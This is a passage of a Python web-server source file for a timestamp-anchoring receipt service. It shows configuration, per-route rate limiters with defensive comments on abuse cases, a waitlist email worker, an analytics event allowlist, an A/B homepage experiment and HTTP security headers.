#!/usr/bin/env python3
"""app.py — stdlib HTTP server for orphograph.

Endpoints:
    GET  /                       — serve web/index.html
    GET  /<asset>                — serve any file under web/
    POST /api/anchor             — body: {"hash_hex": "<64 hex>", "client_label": "optional"}
    GET  /api/receipt/<id>       — return receipt JSON
    GET  /api/verify/<id>        — re-check the receipt locally
    GET  /api/verify_output/<id>?sha256=<hex> — does a received output match the receipt
    GET  /api/health             — liveness
    GET  /api/status             — coarse health and activity only
    GET  /api/stats              — public marketing metrics (counts only, no PII)

Loopback only by default (127.0.0.1). Override with HOST env var for testing.
"""
from __future__ import annotations

import csv
import io
import json
import math
import mimetypes
mimetypes.add_type("font/woff2", ".woff2")  # serve self-hosted fonts with correct type (X-Content-Type-Options: nosniff is set)
import os
import posixpath
import queue
import re
import secrets
import sys
import threading
import time
from datetime import datetime, timedelta, timezone
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path
from urllib.parse import unquote_plus

sys.path.insert(0, str(Path(__file__).resolve().parent))
import engine  # noqa: E402
import delivery_store as proofs  # noqa: E402
import acceptance_hook  # noqa: E402
import chatgpt_remote  # noqa: E402
import hosted_mcp  # noqa: E402
import a2a_remote  # noqa: E402
import analytics  # noqa: E402
import api_keys  # noqa: E402
import blog  # noqa: E402
import og_svg  # noqa: E402
import public_config  # noqa: E402
import badge_svg  # noqa: E402
import credits  # noqa: E402
import lightning  # noqa: E402
import x402  # noqa: E402
import x402_xrpl  # noqa: E402
import auth  # noqa: E402
import gdpr  # noqa: E402
import health  # noqa: E402
import mailer  # noqa: E402
import merkle  # noqa: E402
# Optional module — additive signature feature. MUST NOT crash app startup if
# its Ed25519 backend is missing in the build. Set to None on failure so
# dependent code paths feature-flag themselves off.
try:
    import manifest_signature  # noqa: E402
except Exception as _e:  # noqa: BLE001
    sys.stderr.write(f"[startup] manifest_signature unavailable: {_e}\n")
    manifest_signature = None  # type: ignore[assignment]
# Same rule for the Standing Record's office-signature check, which is built
# on manifest_signature. Without it the page lists nothing, which is the safe
# side: it never lists a row it could not check.
try:
    import standing_record  # noqa: E402
except Exception as _e:  # noqa: BLE001
    sys.stderr.write(f"[startup] standing_record unavailable: {_e}\n")
    standing_record = None  # type: ignore[assignment]
import stats  # noqa: E402
from public_status import PublicStatus  # noqa: E402
import stripe_api  # noqa: E402
import stripe_webhook  # noqa: E402
import nowpayments_api  # noqa: E402
import nowpayments_webhook  # noqa: E402
import xrpl_pay  # noqa: E402
import subscriptions  # noqa: E402
import teams  # noqa: E402
from email_fold import LOWERCASE_HINT, fold_email, needs_lowercase  # noqa: E402
import unsubscribe  # noqa: E402
import newsletter  # noqa: E402
import waitlist  # noqa: E402
import webhooks  # noqa: E402
try:
    import payout_monitor  # noqa: E402
except ImportError:  # pragma: no cover
    payout_monitor = None  # type: ignore
from http.cookies import SimpleCookie  # noqa: E402
from rate_limit import TokenBucket, truncate_ip  # noqa: E402
import request_mode  # noqa: E402

ROOT = Path(__file__).resolve().parent.parent
WEB_DIR = ROOT / "web"

HOST = os.environ.get("HOST", "127.0.0.1")
PORT = int(os.environ.get("PORT", "8989"))
# A request whose response starts this many seconds after its request line
# gets a `slow` access-log line with the duration (@stats-cold-start).
SLOW_REQUEST_SEC = float(os.environ.get("ORPHO_SLOW_REQUEST_SEC", "2.0"))

MAX_BODY_BYTES = 4096  # we only accept tiny JSON payloads
MAX_WEBHOOK_BODY_BYTES = 256 * 1024
REQUEST_TIMEOUT_SEC = 30
MAX_BATCH_BODY_BYTES = 64 * 1024
MAX_BATCH_ITEMS = 50
# Folder-anchor manifests carry one entry per file. 8 MiB ≈ 50K files at
# ~150 bytes/leaf (path + 64-hex file digest + 64-hex leaf hex + size).
# Larger folders are a v2 problem (paginated/chunked upload).
MAX_FOLDER_MANIFEST_BYTES = 8 * 1024 * 1024
MAX_FOLDER_LEAVES = 50_000
RECEIPT_ID_RE = re.compile(r"^[A-Za-z0-9_-]{1,64}$")  # secrets.token_urlsafe(12) shape


def _lineage_section_html(rid: str, lineage) -> str:
    """Server-rendered "Version history" section for /r/<rid> (edit-lineage).

    Returns "" unless the receipt carries a committed lineage block whose
    fields re-validate against the receipt-id / lowercase-hex alphabets.
    Defense in depth: the values were validated at anchor time, but they are
    being placed into HTML here, so re-check before injection — both
    alphabets are HTML-inert, so no escaping pass is needed (same argument
    as the {{RECEIPT_ID}} substitution below). CSP-safe: markup only, no
    inline style or script; all styling lives in web/receipt.css.
    """
    if not isinstance(lineage, dict) or not lineage.get("committed"):
        return ""
    parent_id = lineage.get("parent_receipt_id")
    parent_root = lineage.get("parent_root")
    if not isinstance(parent_id, str) or not RECEIPT_ID_RE.match(parent_id):
        return ""
    if not engine._is_hex(parent_root, 64):
        return ""
    parent_found = (engine.RECEIPTS_DIR / parent_id / "receipt.json").exists()
    if parent_found:
        # /r/<id> is the canonical receipt URL for both kinds — folder
        # parents forward to their /certificate view client-side.
        parent_node = f'<a class="mono lineage-id" href="/r/{parent_id}">{parent_id}</a>'
        parent_note = ""
    else:
        parent_node = f'<span class="mono lineage-id">{parent_id}</span>'
        parent_note = (
            '  <p class="muted small lineage-missing">The parent receipt does not '
            "resolve on this server; its committed root is shown above.</p>\n"
        )
    root_short = f"{parent_root[:10]}&hellip;{parent_root[-6:]}"
    return (
        '<section id="version-history" class="version-history needs-record" '
        'aria-label="Version history">\n'
        "  <h2>Version history</h2>\n"
        '  <p class="lineage-chain">\n'
        '    <span class="lineage-hop"><span class="lineage-hop-label">This version</span>'
        f'<span class="mono lineage-id">{rid}</span></span>\n'
        '    <span class="lineage-arrow" aria-hidden="true">&#8594;</span>\n'
        '    <span class="lineage-hop"><span class="lineage-hop-label">Parent</span>'
        f"{parent_node}</span>\n"
        "  </p>\n"
        '  <p class="muted small lineage-root-line">Parent anchored root '
        f'<code class="mono lineage-root" title="{parent_root}">{root_short}</code></p>\n'
        f"{parent_note}"
        '  <p class="muted small lineage-scope">Lineage shows only that this '
        "version&#8217;s anchored root committed to the parent&#8217;s anchored root. "
        "It does not show what changed, when the edit happened, or who made it.</p>\n"
        "</section>"
    )
TOKEN_RE = re.compile(r"^[A-Za-z0-9_-]{16,64}$")
EMAIL_RE = re.compile(r"^[^@\s,]{1,64}@[^@\s,]{1,255}$")


def _utf8_encodable(text: str) -> bool:
    try:
        text.encode("utf-8")
    except UnicodeEncodeError:
        return False
    return True
COOKIE_SECURE = os.environ.get("ORPHO_COOKIE_SECURE", "1") != "0"
TRUST_PROXY_HEADERS = os.environ.get("ORPHO_TRUST_PROXY_HEADERS", "0") == "1"
# Platform-set real-client-IP header. Fly.io sets `Fly-Client-IP` to the true
# connecting IP at its edge; unlike X-Forwarded-For, the client cannot forge it.
# Used in preference to XFF for rate-limit bucketing so the limiter can't be
# bypassed by rotating a client-supplied XFF value.
REAL_IP_HEADER = os.environ.get("ORPHO_REAL_IP_HEADER", "Fly-Client-IP")
# CDN-set real-client-IP header. Cloudflare sets `CF-Connecting-IP` to the true
# visitor IP at ITS edge. This matters because the site is fronted by
# Cloudflare: the connection Fly.io sees originates from a Cloudflare egress
# node, so BOTH the socket peer AND `Fly-Client-IP` are Cloudflare-owned
# addresses, not the visitor's. Cloudflare rotates egress per request, so one
# visitor's successive events land in several different /24s. Used for the
# funnel-analytics ip_trunc field only — see `_resolve_analytics_ip`.
CDN_CLIENT_IP_HEADER = os.environ.get("ORPHO_CDN_CLIENT_IP_HEADER", "CF-Connecting-IP")


def _resolve_analytics_ip(cdn_ip_value: str, xff_value: str, peer_addr: str,
                          trust_proxy: bool) -> tuple[str, str]:
    """Pick the visitor IP for funnel analytics. Pure (no I/O) for testing.

    Returns (ip, source) where source is one of "cf" | "xff" | "socket" so
    every logged row self-declares where its address came from. Precedence:

      1. CF-Connecting-IP  — Cloudflare's true-visitor header ("cf")
      2. first (leftmost) X-Forwarded-For entry — the original client as
         recorded by the first proxy in the chain ("xff")
      3. the socket peer address — last resort ("socket")

    Deliberately DIFFERENT from `_resolve_peer_ip`, which serves rate-limit
    bucketing and therefore takes the RIGHTMOST XFF entry (the leftmost token
    is client-supplied and rotating it would mint unlimited fresh limiter
    buckets). Analytics wants the most accurate available *identity* rather
    than the least forgeable one, so it reads leftmost. The tradeoff is
    accepted knowingly: these values are advisory counts, never an
    authorization or throttling input.

    The `trust_proxy` gate is inherited from `_resolve_peer_ip` — with no
    trusted proxy in front, client-supplied headers are ignored entirely and
    the row records ("socket"). Production sets ORPHO_TRUST_PROXY_HEADERS=1.

    Caller truncates; this function never returns a truncated value.
    """
    peer = peer_addr or ""
    if not trust_proxy:
        return peer, "socket"
    cdn = (cdn_ip_value or "").strip()
    if cdn:
        return cdn, "cf"
    parts = [p.strip() for p in (xff_value or "").split(",") if p.strip()]
    if parts:
        return parts[0], "xff"
    return peer, "socket"


def _resolve_peer_ip(real_ip_value: str, xff_value: str, peer_addr: str,
                     trust_proxy: bool) -> str:
    """Pick the client IP for rate-limit bucketing. Pure (no I/O) for testing.

    When behind a trusted proxy, prefer the platform real-IP header
    (Fly-Client-IP) which the client cannot forge. Otherwise fall back to the
    RIGHTMOST X-Forwarded-For entry: proxies APPEND the true connecting IP to
    the right of any client-supplied value, so the leftmost token is
    attacker-controlled and using it would let a client rotate XFF to mint
    unlimited fresh rate-limit buckets. With no trusted proxy, only the real
    socket peer counts (client-supplied headers must never bypass limits).
    """
    peer = peer_addr or ""
    if not trust_proxy:
        return peer
    real = (real_ip_value or "").strip()
    if real:
        return real
    parts = [p.strip() for p in (xff_value or "").split(",") if p.strip()]
    return parts[-1] if parts else peer
ALLOW_UNSIGNED_WEBHOOK_PROBE = os.environ.get("ORPHO_ALLOW_UNSIGNED_WEBHOOK_PROBE", "0") == "1"
ALLOWED_STATIC_SUFFIXES = {
    ".html", ".css", ".js", ".svg", ".png", ".ico", ".webmanifest",
    ".json", ".txt", ".ots",  # sample receipt assets under web/sample/
    ".py", ".md", ".tar", ".gz",  # self-hosted OSS verifier under web/verify/
    ".zip",  # offline verifier kit under web/dist/orphograph-verify.zip
    ".xml",  # sitemap.xml for SEO discoverability
    ".woff2",  # self-hosted OFL fonts under web/fonts/ (Fraunces / Spectral / IBM Plex Mono)
}

# 10 anchors/hour/IP by default; refills at 10/3600 = ~0.00278 tokens/sec
# Free-tier rate limit, server-clock-enforced.
#
# Default: 3 anchors per 24h rolling window per IP-prefix bucket.
# Implementation: token bucket with capacity=3 tokens and refill=3/86400 per
# second. The user gets 3 anchors per UTC day on average; a fresh token drops
# in roughly every 8 hours. Because the server uses its own monotonic clock,
# clients cannot bypass the limit by changing their device's time zone or
# system clock — the bucket lives on the server, not the browser.
#
# Operators can override by setting RATE_LIMIT_PER_DAY (preferred) or
# RATE_LIMIT_PER_HOUR (legacy; multiplied by 24 if set).
_legacy_per_hour = os.environ.get("RATE_LIMIT_PER_HOUR")
if _legacy_per_hour and not os.environ.get("RATE_LIMIT_PER_DAY"):
    _per_day_default = str(int(_legacy_per_hour) * 24)
else:
    _per_day_default = "3"
ANCHOR_RATE_CAPACITY = int(os.environ.get("RATE_LIMIT_PER_DAY", _per_day_default))
ANCHOR_RATE_REFILL = ANCHOR_RATE_CAPACITY / 86400.0
ANCHOR_RATE_WINDOW_LABEL = "24h"
# Durability threshold for the `low_redundancy` flag. Counted in DISTINCT
# upstream calendars (engine.distinct_calendars), NOT in server
# acknowledgements: a.pool and b.pool are aggregators for alice and bob, so
# a.pool + alice + b.pool is three acknowledgements resting on two calendars
# under one operator. Default 3 is unchanged in value and stricter in meaning
# — with four distinct calendars of which two (alice, bob) share an operator,
# any three distinct calendars necessarily span at least two operators.
# Maximum meaningful value is engine.CALENDARS_DISTINCT_TOTAL (4); a higher
# setting flags every receipt.
MIN_CALENDARS_OK = int(os.environ.get("MIN_CALENDARS_OK", "3"))
STRIPE_WEBHOOK_SECRET = os.environ.get("STRIPE_WEBHOOK_SECRET", "")
NOWPAYMENTS_IPN_SECRET = os.environ.get("NOWPAYMENTS_IPN_SECRET", "")
DATA_DIR = Path(os.environ.get("ORPHO_DATA_DIR", str(ROOT / "data") if (ROOT / "data").is_dir() else str(ROOT)))
# HEAD never writes under the data dir, whichever route it reaches.
request_mode.guard_writes_under(DATA_DIR)
RATE_LIMIT_SNAPSHOT = Path(os.environ.get(
    "ORPHO_RATE_LIMIT_SNAPSHOT", str(DATA_DIR / "rate_limit_state.json")
))
# Admin operational toggles (set to "1" to enable)
ORPHO_MAINTENANCE_MODE = os.environ.get("ORPHO_MAINTENANCE_MODE", "0") == "1"
_PUBLIC_STATUS = PublicStatus(engine.RECEIPTS_DIR, health.DATA_DIR / "upgrade_log.jsonl", engine.LEDGER)
ORPHO_DISABLE_CHECKOUT = os.environ.get("ORPHO_DISABLE_CHECKOUT", "0") == "1"
ORPHO_DISABLE_ANCHORING = os.environ.get("ORPHO_DISABLE_ANCHORING", "0") == "1"

_anchor_limiter = TokenBucket(
    ANCHOR_RATE_CAPACITY,
    ANCHOR_RATE_REFILL,
    snapshot_path=RATE_LIMIT_SNAPSHOT,
)

# Starting a checkout, card or crypto, is a buyer about to pay. It drew on the
# anchor bucket (3 a day per address in production), so a buyer who opened
# checkout a fourth time in a day from one /24 (a retry after a declined card,
# a second pack, a household on one network) was refused for hours. Founder
# decision 2026-09-26: its own bucket. 10 at once, then 10 an hour, per rail
# and address, which still bounds how many sessions and invoices one caller
# can make the providers create. In-memory: a restart refilling it is harmless.
# CHECKOUT_RATE_PER_HOUR overrides the 10, so an operator can tighten it in an
# incident with an env change, as RATE_LIMIT_PER_DAY did while checkout shared it.
# A non-integer falls back to 10 with a log line rather than failing the boot
# (which would take every route down with checkout), and the floor is 1 an
# hour: the off switch is ORPHO_DISABLE_CHECKOUT, not this.
CHECKOUT_RATE_CAPACITY = max(1, public_config._int_env("CHECKOUT_RATE_PER_HOUR", 10))
CHECKOUT_RATE_REFILL = CHECKOUT_RATE_CAPACITY / 3600.0
_checkout_limiter = TokenBucket(CHECKOUT_RATE_CAPACITY, CHECKOUT_RATE_REFILL)

# /api/anchor_folder reads and re-hashes up to 8 MB / 50,000 leaves before it
# can tell a valid manifest from a bad one, and validation now comes before
# any charge, so the charge can no longer be what bounds that work. Two
# things do. A rejected manifest spends a per-address budget of its own (a
# valid one spends nothing here), checked before the body is read. And one
# address has one folder request in flight at a time: one 8 MB manifest
# peaks near 15 MB on a 512 MB machine, and 25 concurrent corrupt manifests
# from one fresh address reached 369 MB before this bound. Per address, not
# a global slot count, so a slow upload can only hold up its own sender.
FOLDER_REJECT_CAPACITY = 10
FOLDER_REJECT_REFILL = 10 / 3600.0  # then one every 6 minutes
_folder_reject_limiter = TokenBucket(FOLDER_REJECT_CAPACITY, FOLDER_REJECT_REFILL)
_folder_in_flight: set[str] = set()
_folder_in_flight_lock = threading.Lock()

# Read-only status lookups the buyer's own page makes after paying:
# web/pay/success.js polls /api/nowpayments/order/<id> up to 6 times, and
# web/buy.js asks /api/stripe/session once per load. Both used to draw on
# _anchor_limiter, whose budget is 3 per day per IP prefix, so the 4th poll
# answered 429 for ~8 hours and a payment credited after the 3rd poll never
# showed as confirmed (measured in production 2026-09-22: 200,200,200,429).
# The ids are unguessable, so this bucket only has to stop a tight loop, not
# ration a day. In-memory: a restart refilling it is harmless.
# Keyed per IP prefix (a /24), so buyers behind one shared mobile NAT share it:
# 60 covers ten success pages polling 6 times each.
STATUS_RATE_CAPACITY = 60
STATUS_RATE_REFILL = 60 / 3600.0  # burst 60, then one a minute
_status_limiter = TokenBucket(STATUS_RATE_CAPACITY, STATUS_RATE_REFILL)
# /api/stripe/session makes one live Stripe read per well-formed id, and the
# account's Stripe read limit (100/s) is shared with checkout and the webhook.
# A buyer loads the page a handful of times, so the burst stays small: at 5,
# twenty prefixes are needed to reach Stripe's per-second limit even briefly
# (the old 3/day bucket needed 34). A HEAD has a bucket of its own, the same
# size (request_mode, rate_limit.TokenBucket), so a prefix sending both can make 10 reads and
# ten prefixes are needed. No ceiling shared across callers: one would let a
# few prefixes lock every buyer out.
SESSION_LOOKUP_CAPACITY = 5
SESSION_LOOKUP_REFILL = 5 / 3600.0
_session_lookup_limiter = TokenBucket(SESSION_LOOKUP_CAPACITY, SESSION_LOOKUP_REFILL)
# /api/me/cancel-subscription and /reactivate-subscription each make one live
# Stripe write, and had no limit: 20 requests from one session made 20 Stripe
# calls (measured 2026-09-26). Keyed per ACCOUNT, and one bucket for both
# routes so alternating them does not double the budget. Not _anchor_limiter:
# its production budget is 3 a day, and a customer who cancels, changes their
# mind and tries again must not be locked out of their own subscription for
# hours. In-memory: a restart refilling it only restores a few Stripe calls.
SUB_CHANGE_CAPACITY = 10
SUB_CHANGE_REFILL = 10 / 3600.0  # burst 10, then one every 6 minutes
_sub_change_limiter = TokenBucket(SUB_CHANGE_CAPACITY, SUB_CHANGE_REFILL)
# Lightning invoices. Each one is an upstream create at the Lightning backend,
# and both /api/ln/quote and a free /api/anchor past its allowance minted a
# fresh one per request with no limit (25 requests, 25 upstream invoices,
# measured 2026-09-26). One bucket per client for both paths; past it the
# anchor path answers the plain 429 and the quote path answers 429.
# An invoice that is paid and spent on an anchor gives its token back (see
# the mark_spent call in the anchor handler), so the budget only counts
# invoices nobody paid. The token goes back to the client key that spends
# the credential, which is the one that asked for it unless the agent moved.
# In-memory like the buckets above.
LN_INVOICE_CAPACITY = 20
LN_INVOICE_REFILL = 20 / 3600.0  # burst 20, then one every 3 minutes
_ln_invoice_limiter = TokenBucket(LN_INVOICE_CAPACITY, LN_INVOICE_REFILL)

# Sign-out is unauthenticated. It used to append a `revoked` row for any
# cookie value at all, so one address could grow the session ledger by 1,237
# rows a second, and every session lookup reads that ledger line by line
# (about 6 s per request at a million rows, measured 2026-09-26). Only a live
# session is revoked now, and that is what stops the growth.
#
# This bucket counts misses, cookies that are not a live session, the way
# _founder_fail_limiter counts only failed guesses, and refuses them once an
# address has sent too many. It does not save the ledger scan: the scan is
# how a sign-out learns whether the session is live, and it has to come
# first. When the bucket was asked first, junk cookies from one address (one
# office, one mobile network's shared NAT) got the next real sign-out from it
# refused, with its session left live. A live session is always revoked and
# answered 200, whatever the bucket holds. /api/me pays the same scan for any
# cookie, so the scan cost is not this route's to bound. It is not
# _anchor_limiter, whose budget is 3 a day per address in production
# (fly.toml).
SIGNOUT_MISS_CAPACITY = 20
SIGNOUT_MISS_REFILL = 20 / 3600.0  # burst 20, then one every 3 minutes
_signout_miss_limiter = TokenBucket(SIGNOUT_MISS_CAPACITY, SIGNOUT_MISS_REFILL)

# API key issuance, per account. Every POST /api/me/api-key appends to the
# key ledger that each keyed anchor and vault request reads, and nothing
# bounded it: 150 issuances in a row all answered 200 (2026-09-25). A person
# rotates a key a handful of times, so 5 at once and then one every 12
# minutes. Keyed on fold_email(session email) so spellings of one mailbox
# share it, the same fold the key ledger counts live keys by. str.lower()
# here put a U+212A KELVIN SIGN spelling of "karl@x" in karl@x's bucket, so
# one account could spend another's. A double click spends 2. In-memory: a
# restart refilling it is harmless.
API_KEY_ISSUE_CAPACITY = 5
API_KEY_ISSUE_REFILL = 5 / 3600.0
_api_key_issue_limiter = TokenBucket(API_KEY_ISSUE_CAPACITY, API_KEY_ISSUE_REFILL)

# Funnel-event limiter: 60 events / IP / minute. Separate bucket so noisy
# analytics traffic can't burn the anchor-rate budget (and vice versa).
# Cookieless: keyed by truncated IP only. In-memory only (no snapshot) —
# analytics is best-effort and a restart resetting the bucket is fine.
EVENT_RATE_CAPACITY = 60
EVENT_RATE_REFILL = 60 / 60.0  # 1 token/sec refill, burst 60
_event_limiter = TokenBucket(EVENT_RATE_CAPACITY, EVENT_RATE_REFILL)

# The waitlist confirm button (POST /api/waitlist/confirm). Each press reads
# the waitlist ledger to find the confirmation its token names, so a tight
# loop of presses is a loop of full ledger reads. Not _anchor_limiter: its
# production budget is 3 a day per address prefix, and people confirming
# from one office or one mobile network's shared NAT must not be refused for
# hours. A person presses it once, maybe twice. Keyed per address prefix.
# In-memory: a restart refilling it is harmless.
WAITLIST_CONFIRM_CAPACITY = 20
WAITLIST_CONFIRM_REFILL = 20 / 3600.0  # burst 20, then one every 3 minutes
_waitlist_confirm_limiter = TokenBucket(WAITLIST_CONFIRM_CAPACITY, WAITLIST_CONFIRM_REFILL)

# The unsubscribe POST appends a suppression row on every press (re-append, so
# a known and an unknown address make the same write), and every marketing
# send scans that ledger. Keyed per (address prefix, folded address): a loop
# of POSTs for ONE address is what grew the file, while a mailbox provider's
# one-click POSTs for many different recipients come from one server and must
# stay unthrottled (RFC 8058). A person presses it once or twice; the burst
# covers a provider asking again and again (test_unsubscribe_failed_write
# asks 16 times and must get the same answer each time). In-memory: a
# restart refilling it is fine.
UNSUB_POST_CAPACITY = 20
UNSUB_POST_REFILL = 10 / 3600.0  # burst 20 per address, then one every 6 minutes
_unsub_post_limiter = TokenBucket(UNSUB_POST_CAPACITY, UNSUB_POST_REFILL)

# How long the receipt privacy toggle waits for the upgrade worker's
# per-receipt lock before answering 503 (retry); see the toggle handler.
PRIVACY_TOGGLE_LOCK_WAIT_SEC = 3.0

# Waitlist confirmation emails go out on ONE worker thread, after the signup
# has been answered. After, because the answer must not depend on whether an
# address gets an email: a new address would wait on the mail round trip and
# a listed one would not, the difference that once let /api/pack/recover's
# timing say who had a pack. One worker, so a burst of signups queues instead
# of fanning out into threads that all read and append the same ledger, and
# jobs are decided in the order the signups were answered. Bounded: a full
# queue means that signup gets no email, the safe way for a public form to
# fail. Started on first use, so importing this module starts no thread.
_WAITLIST_CONFIRM_QUEUE: "queue.Queue[tuple[str, str]]" = queue.Queue(maxsize=1000)
_waitlist_confirm_worker_lock = threading.Lock()
_waitlist_confirm_worker: threading.Thread | None = None


def _run_waitlist_confirmations() -> None:
    while True:
        email, interest = _WAITLIST_CONFIRM_QUEUE.get()
        try:
            newsletter.request_confirmation(email, interest)
        except Exception as e:  # noqa: BLE001  (one bad job must not stop the worker)
            sys.stderr.write(f"[waitlist] confirmation email failed for "
                             f"{auth.mask_email(email)}: {type(e).__name__}\n")


def _queue_waitlist_confirmation(email: str, interest: str) -> None:
    global _waitlist_confirm_worker
    with _waitlist_confirm_worker_lock:
        if _waitlist_confirm_worker is None or not _waitlist_confirm_worker.is_alive():
            _waitlist_confirm_worker = threading.Thread(
                target=_run_waitlist_confirmations, name="waitlist-confirm", daemon=True)
            _waitlist_confirm_worker.start()
    try:
        _WAITLIST_CONFIRM_QUEUE.put_nowait((email, interest))
    except queue.Full:
        sys.stderr.write(f"[waitlist] confirmation queue full; no email to "
                         f"{auth.mask_email(email)}\n")

# Founder-token brute-force limiter (2026-07-18 latent-security pass).
# Counts FAILED X-Orpho-Founder guesses per truncated client IP; a correct
# token never consumes, so the legitimate founder sees zero behavior change.
# After 20 failed guesses the gate stops comparing entirely (still answers
# 404, identical to a wrong token) until the bucket refills — 1 attempt
# every 3 minutes. In-memory like _event_limiter: a restart resetting the
# quota is acceptable for a defense-in-depth control.
FOUNDER_FAIL_CAPACITY = 20
FOUNDER_FAIL_REFILL = 20 / 3600.0  # full recovery in 1 hour
# method_neutral: a failed guess counts the same on HEAD (request_mode).
_founder_fail_limiter = TokenBucket(FOUNDER_FAIL_CAPACITY, FOUNDER_FAIL_REFILL,
                                    method_neutral=True)

# Global (all-IPs) founder-failure counter (funnel-hygiene pass). The per-IP
# bucket above is keyed on truncated client IP, so an attacker rotating source
# addresses mints a fresh 20-guess budget per /24. This second bucket counts
# every failed guess regardless of origin: once FOUNDER_GLOBAL_FAIL_CAPACITY
# failures accumulate across the whole fleet, the gate refuses (identical 404)
# until refill. Same failures-only semantics — a correct token never consumes,
# so the founder is only impacted while an active spray is underway.
FOUNDER_GLOBAL_FAIL_CAPACITY = 100
FOUNDER_GLOBAL_FAIL_REFILL = 100 / 3600.0  # full recovery in 1 hour
_founder_fail_global_limiter = TokenBucket(FOUNDER_GLOBAL_FAIL_CAPACITY, FOUNDER_GLOBAL_FAIL_REFILL,
                                           method_neutral=True)
_FOUNDER_GLOBAL_FAIL_KEY = "founder-fail:GLOBAL"

# Allowlist for the funnel events the client actually emits. Any value outside
# this set is rejected with 400. This set MUST stay in sync with every
# track()/orphoEvent() call in web/**/*.js — tests/test_funnel_event_whitelist.py
# greps the client JS and fails if a client-emitted name is missing here (that
# gap is exactly what silently dropped the homepage funnel before this fix).
# The stored row is always {ts, event, page, ip_trunc}; the event name is a
# fixed vocabulary label, so adding names here cannot widen what is persisted.
FUNNEL_EVENTS = frozenset({
    # page + section visibility
    "page_view",           # any page load (homepage, LP); page= distinguishes
    "drop_zone_visible",   # #drop scrolled into view (homepage)
    # anchor funnel
    "anchor_start",        # user began an anchor (cream/app.js homepage)
    "anchor_done",         # anchor completed (cream/app.js homepage)
    "file_anchored",       # anchor completed (dark/v2.js homepage)
    # purchase / pricing intent
    "buy_pack_click",      # clicked buy-pack CTA
    "buy_personal_click",  # clicked buy-personal CTA
    "billing_toggle",      # toggled monthly/annual pricing
    "pack_waitlist_join",  # joined a pack waitlist
    # /lp/agent-receipts demand instrument (2026-08-19). BOTH outcomes are
    # listed: a submit that never lands is the one event a demand meter must
    # not silently drop, because a missing failure reads as absent interest.
    "lp_notify_submit",    # waitlist capture accepted on the agent-receipts LP
    "lp_notify_error",     # waitlist capture attempted and failed
    "checkout_clicked",    # checkout initiated (v2)
    "checkout_error",      # checkout attempt errored (v2) — funnel-loss signal
    "checkout_returned_success",  # returned from Stripe success
    # engagement / secondary CTAs
    "try_sample_click",    # clicked "try a sample"
    "verify_sample_click", # clicked "verify sample"
    "share_link_click",    # clicked a share link
    "lp_cta_clicked",      # landing-page CTA click
    # scroll-depth telemetry (native, cookieless — see web/assets/scroll-depth.js)
    "scroll_25",           # visitor scrolled past 25% of the page (fires once)
    "scroll_50",           # visitor scrolled past 50% of the page (fires once)
    "scroll_75",           # visitor scrolled past 75% of the page (fires once)
    "scroll_100",          # visitor reached the bottom of the page (fires once)
})
FUNNEL_EVENT_FIELDS = frozenset({"event", "page"})
FUNNEL_EVENTS_PATH = DATA_DIR / "events.jsonl"
MAX_EVENT_PAGE_LEN = 256

# ── homepage A/B experiment (cream "/" vs dark "/v2" document) ──────────────
# ORPHO_AB_HOME = fraction of first-time human visitors who get the dark
# document served AT "/" (0 = experiment off). Read per-request so ops can
# flip it via env without code changes and tests can toggle it. Assignment is
# sticky via a 1-bit HttpOnly cookie; bots always get cream (SEO stability).
# Measurement is entirely server-side into data/ab_home.jsonl — the funnel
# collector's privacy contract (no cookies recorded) stays untouched.
AB_HOME_COOKIE = "orpho_ab_home"
AB_LOG_PATH = DATA_DIR / "ab_home.jsonl"
# The ledger shares the data volume with receipts and the credit ledger, and
# any client can forge the arm cookie, so it stops growing here.
AB_LOG_MAX_BYTES = 16 * 1024 * 1024
# The checkout page itself. Its .css/.js, redirect hops and 404 neighbours are
# not a person reaching checkout.
AB_CHECKOUT_PATHS = frozenset({"/pay/crypto", "/pay/crypto/"})
_AB_BOT_RE = re.compile(
    r"bot|crawl|spider|slurp|bingpreview|facebookexternalhit|twitterbot|"
    r"linkedinbot|whatsapp|telegram|lighthouse|headless|python-urllib|"
    r"python-requests|curl|wget",
    re.I,
)


def _subscription_active_for(email: str | None) -> bool:
    """True if `email` has an active subscription directly OR via team membership.

    Team members inherit their team owner's subscription benefits. This single
    helper centralizes the inheritance so endpoints stay readable.
    """
    if not email:
        return False
    if subscriptions.is_active(email):
        return True
    owner = teams.owner_email_for(email)
    if owner and owner != email and subscriptions.is_active(owner):
        return True
    return False


class _HeadBodySuppressor:
    """Forward the header block to the real socket, swallow the body.

    Used only by do_HEAD. `suppress` flips to True the moment end_headers()
    has flushed, so status line and headers reach the client verbatim and
    every subsequent write (the body GET would have sent) is dropped. The
    reported byte count stays truthful to the caller so writers that check
    it — shutil.copyfileobj and friends — behave normally.
    """

    def __init__(self, wfile) -> None:
        self._wfile = wfile
        self.suppress = False

    def write(self, data):
        if self.suppress:
            return len(data) if data is not None else 0
        return self._wfile.write(data)

    def __getattr__(self, name):
        return getattr(self._wfile, name)


def _security_headers(handler: BaseHTTPRequestHandler) -> None:
    if (getattr(handler, "path", "") or "").split("?", 1)[0] == hosted_mcp.ROUTE:
        handler.send_header("Vary", hosted_mcp.VARY)
    handler.send_header("X-Content-Type-Options", "nosniff")
    handler.send_header("X-Frame-Options", "DENY")
    handler.send_header("Referrer-Policy", "strict-origin-when-cross-origin")
    handler.send_header("Strict-Transport-Security", "max-age=31536000; includeSubDomains")
    # Deny powerful browser features the site never uses. clipboard-write is
    # deliberately NOT in this deny list: the copy-to-clipboard buttons on the
    # receipt/account/pay pages depend on navigator.clipboard (defaults to
    # self-allowed). camera/microphone/geolocation/usb/payment are unused by any
    # page (verified: no getUserMedia / BarcodeDetector / geolocation in web/).
    handler.send_header(
        "Permissions-Policy",
        "camera=(), microphone=(), geolocation=(), usb=(), payment=(), "
        "accelerometer=(), gyroscope=(), magnetometer=()",
    )
    handler.send_header(
        "Content-Security-Policy",
        "default-src 'self'; script-src 'self'; style-src 'self'; "
        "img-src 'self' data:; connect-src 'self'; "
        "frame-ancestors 'none'; base-uri 'self'; form-action 'self'",
    )
    # CORS: /api/verify/* and the embeddable badge SVG are intentionally
    # cross-origin-readable. Both surface only public-receipt fields that
    # are already publicly reachable via /r/<id> and /api/badge/<id>.svg,
    # so adding Access-Control-Allow-Origin: * does not change the
    # disclosure surface. Required for the embeddable widget at
    # /badge.html to function on third-party sites.
    try:
        rpath = getattr(handler, "path", "") or ""
        if (
            rpath.startswith("/api/verify/")
            or rpath.startswith("/api/verify_folder/")
            or rpath.startswith("/api/verify_output/")
            or rpath.startswith("/api/badge/")
            or rpath == "/api/inclusion_proof"
        ):
